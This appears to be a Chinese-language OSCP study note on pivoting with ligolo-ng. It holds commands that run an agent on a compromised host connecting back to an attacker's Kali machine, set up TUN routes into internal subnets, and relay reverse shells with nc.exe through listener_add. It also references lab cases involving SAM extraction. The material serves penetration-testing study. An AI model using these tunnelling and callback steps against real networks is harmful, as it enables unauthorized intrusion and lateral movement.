# 💥 Ligolo-ng 內網隧道與跳板建立 (ligolo-ng)

本文件說明利用 `ligolo-ng` 工具建立基於 TUN 虛擬網卡的進階內網穿透 (Pivoting)、跳板建置與路由轉發實戰技巧。

---

## 🔍 漏洞成因與原理

在滲透測試中，當攻擊者成功接管 DMZ 區的一台邊界主機（具有雙網卡或可通往內部內網段）後，需要將 Kali 攻擊機的網路封包穿透至內網。

`ligolo-ng` 是一款基於 Go 語言開發的高效能 Pivoting 工具。與傳統基於 SOCKS4/5 代理（如 Chisel、SSH Tunneling）不同，`ligolo-ng` 利用 Kali 端建立的 TUN 虛擬網卡與目標機上執行的 Agent，建立直接的 Layer 3 TUN 隧道。這使得攻擊者可以在 Kali 端直接使用 `nmap`、`rustscan`、`impacket`、`nxc` 等一般工具對內部子網段（如 `10.10.x.0/24`）進行直連掃描與攻擊，無須透過 `proxychains` 前綴。

---

## 🛠️ 常見利用與繞過技巧

### 1. Kali 端啟動 Proxy 監聽
在 Kali 攻擊機上啟動 Proxy 監聽服務（預設埠為 11601）：
```bash
sudo ./proxy -selfcert
```

### 2. 被控邊界主機 (跳板) 執行 Agent
將對應目標 OS（Windows/Linux）的 `agent` 上傳至已取得 Shell 的跳板主機，並連接回 Kali：
```powershell
# Windows 跳板端
.\agent.exe -connect <KALI_IP>:11601 -ignore-cert
```

### 3. Kali 端建立 TUN 網卡與路由設定
當 Agent 成功連接後，在 Kali 端進行 TUN 介面配置：
1. **Ligolo Proxy 控制台選擇 Session 並啟動**：
   ```text
   ligolo-ng » session
   ? Specify a session : 1
   [Agent : ...] » start
   ```
2. **在 Kali 終端機建立 TUN 網卡並新增目標內網路由**：
   ```bash
   sudo ip tuntap add dev ligolo mode tun
   sudo ip link set ligolo up
   sudo ip route add 10.10.178.0/24 dev ligolo
   ```
3. 成功設定後即可在 Kali 本地直接掃描與訪問 `10.10.178.x` 網段內的所有主機服務。

### 4. 內網主機回連限制繞過 (Reverse Port Forwarding / listener_add)
當內網主機（如內網的 MS02）因為防火牆或網絡隔離限制，無法直接連線至攻擊機 Kali，但能連線至邊界跳板主機（如 MS01）時，可利用 `ligolo-ng` 的 `listener_add` 功能在邊界 Agent 端開啟連接埠監聽，將連線流量反向轉發回 Kali。

1. **在 Ligolo Proxy 終端中為該 Session 新增遠端監聽**：
   ```text
   [Agent : ...] » listener_add --addr 0.0.0.0:888 --to 127.0.0.1:888
   ```
2. **在內網主機端發起回連至跳板主機**：
   ```cmd
   # 將流量發送給邊界主機 (MS01) 的 888 埠，即可轉發回 Kali 上的 127.0.0.1:888
   nc.exe <MS01_IP> 888
   ```

---

# 實戰關聯
*   **靶機應用實例**：
    *   [[OSCP-A]]（在控下外網 Windows 主機 `192.168.x.141 (MS01)` 並提升至 SYSTEM 權限後，上傳 `agent.exe` 連回 Kali 建立 ligolo 隧道，配置 TUN 網卡與路由，成功對內網段 `10.10.178.0/24` (MS02, DC01) 進行直連枚舉與橫向移動）。
    *   [[OSCP-B]]（在外網 MS01 `192.168.x.147` 建立通往內網 `10.10.63.0/24` 的隧道。由於內網主機 MS02 無法直連 Kali 下載檔案或回彈 Shell，因此在 Ligolo Proxy 中使用 `listener_add --addr 0.0.0.0:888 --to 127.0.0.1:888` 建立監聽，成功透過 MS01 作為轉發點接收 MS02 回彈的流量並安全下載 SAM 備份檔）。
